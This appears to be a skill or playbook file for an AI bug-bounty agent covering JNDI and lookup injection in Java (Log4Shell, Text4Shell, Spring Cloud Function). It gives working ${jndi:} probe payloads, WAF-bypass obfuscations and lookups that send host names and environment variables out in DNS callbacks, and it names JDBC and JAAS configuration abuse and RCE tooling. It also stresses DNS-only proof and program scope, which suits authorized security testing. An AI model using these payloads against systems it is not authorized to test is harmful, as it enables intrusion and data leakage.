---
name: jndi_injection
description: JNDI and expression-lookup injection — Log4Shell-style ${jndi:} lookups in logged input, Spring/JNDI datasource and JAAS configuration abuse, Text4Shell/Commons interpolation, with safe DNS-only proof
---

# JNDI / Lookup Injection (Log4Shell family)

Some Java libraries evaluate lookup syntax inside strings: Log4j 2 `${jndi:ldap://...}`
(CVE-2021-44228, < 2.15/2.16), Apache Commons Text `${script:...}`/`${dns:...}`
(CVE-2022-42889, < 1.10), Log4j 1.x `JMSAppender`/`JNDIRealm` configs, Spring
Cloud Function SpEL routing headers, and any feature that lets users configure a
JNDI name or JAAS module (Kafka Connect, JDBC URLs, H2 console). The proof for
bug bounty is a **DNS callback** — not a shell.

## Attack surface

Anything a Java backend might log or interpolate: `User-Agent`, `Referer`,
`X-Forwarded-For`, `X-Api-Version`, `Authorization` (username part), login
username, search terms, `Accept-Language`, cookies, JSON fields, file names,
email addresses, SNI/hostnames in mail servers, chat messages, device names.

Products historically affected: VMware vCenter/Horizon, Apache Solr, Druid,
Struts, Flink, Elasticsearch (old), Minecraft servers, UniFi, Jamf, MobileIron,
Ghidra server, many internal Java admin consoles. Fingerprint first
(`tech_detect`, `cve_queue`).

Configuration-level JNDI: Kafka Connect connector configs (`sasl.jaas.config` with
`JndiLoginModule`), JDBC URLs in "add data source" features
(`jdbc:h2:...INIT=RUNSCRIPT`, PostgreSQL `socketFactory`, MySQL
`autoDeserialize`), Spring `spring.datasource.jndi-name`.

## Detection — probe and signal

Use a unique subdomain per injection point so callbacks identify the field:

```
${jndi:ldap://ua.<id>.<interactsh-host>/a}
${jndi:dns://xff.<id>.<interactsh-host>}
```

| Bypass form (WAFs block the plain string) | Notes |
|---|---|
| `${${lower:j}ndi:${lower:l}dap://h/a}` | lookup nesting |
| `${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://h/a}` | default-value syntax |
| `${jndi:${lower:l}${lower:d}a${lower:p}://h/a}` | |
| `${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//h/a}` | |
| `${jndi:dns://${hostName}.h}` / `${jndi:ldap://${env:USER}.h/a}` | leaks the host name / an env var in the DNS label — proves evaluation and that data flows |
| Commons Text: `${dns:address|<id>.h}` / `${url:UTF-8:http://h/}` | CVE-2022-42889 |
| Spring Cloud Function: header `spring.cloud.function.routing-expression: T(java.net.InetAddress).getByName("<id>.h")` | CVE-2022-22963 |

Spray with `nuclei -tags log4j,jndi` or a header list via `ffuf`, but keep rates
low. Callbacks can arrive minutes later (async log processing) — keep
`interactsh-client` running and correlate by subdomain id.

| Signal | Meaning |
|---|---|
| DNS query for `<id>.<host>` from target IP space | lookup evaluated (vulnerable) — even DNS-only is the finding |
| LDAP connection (TCP 389/1389) after DNS | outbound LDAP allowed → RCE likely possible on old JDKs or via deserialization gadgets |
| DNS from a third-party resolver (Google, Cloudflare) | still the target resolving; confirm with a `${hostName}` label |

## Exploitation boundary

RCE requires serving a malicious LDAP/RMI reference (JNDIExploit, `marshalsec`) or a
deserialization gadget for modern JDKs. **Do not do this on bug bounty targets**
unless the program explicitly allows RCE proof; the DNS callback carrying
`${hostName}` or `${java:version}` is accepted as critical by programs that
remember Log4Shell. If RCE proof is permitted, return a reference that runs a
single DNS lookup (`nslookup <id>.h`) rather than a shell.

## Real-world patterns

`search_disclosed_reports(query="log4j jndi")`:

- Acronis #1425474, #1430622; DoD #1429014; Judge.me #1427589; Adobe #1442644; MTN #1425565 — Log4Shell via headers and form fields.
- Aiven #1529790 — Kafka Connect RCE through a SASL JAAS `JndiLoginModule` configuration.

## Proof standard

- The request with the payload, the field it was in, and interactsh logs showing the DNS (and LDAP, if any) callback from the target with your unique id and an evaluated value (`${hostName}`/`${java:version}`).
- Fingerprint/version evidence for the component.

## Anti-patterns

- Reporting callbacks that came from a security scanner/link-preview bot (check source IP/ASN and timing; repeat once).
- Mass-spraying every header on every host at high rate.
- Running JNDIExploit shells on production.
